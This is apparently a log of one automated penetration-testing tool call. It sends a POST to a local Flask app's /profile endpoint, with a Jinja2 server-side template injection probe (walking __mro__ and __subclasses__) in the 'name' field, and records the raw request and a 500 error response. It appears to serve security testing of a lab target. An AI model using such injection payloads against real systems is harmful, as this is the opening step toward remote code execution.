# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Identifier**: test_subclasses_count_safe
- **Call ID**: 3ELEVr0PZsEWuWpl38Ggl0vokzw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={% if self.__class__.__mro__[1].__subclasses__()|length > 0 %}{{1}}{% endif %}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (539 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 220

name=%7B%25+if+self.__class__.__mro__%5B1%5D.__subclasses__%28%29%7Clength+%3E+0+%25%7D%7B%7B1%7D%7D%7B%25+endif+%25%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 169ns, connect: 133.708µs, server: 12.45157ms, total: 23.312553ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:539] saved to /home/djx/yakit-projects/temp/http-request-3278349564.txt
[info] response packet [size:536] saved to /home/djx/yakit-projects/temp/http-response-2763029320.txt
[info] response packet (536 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:24:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
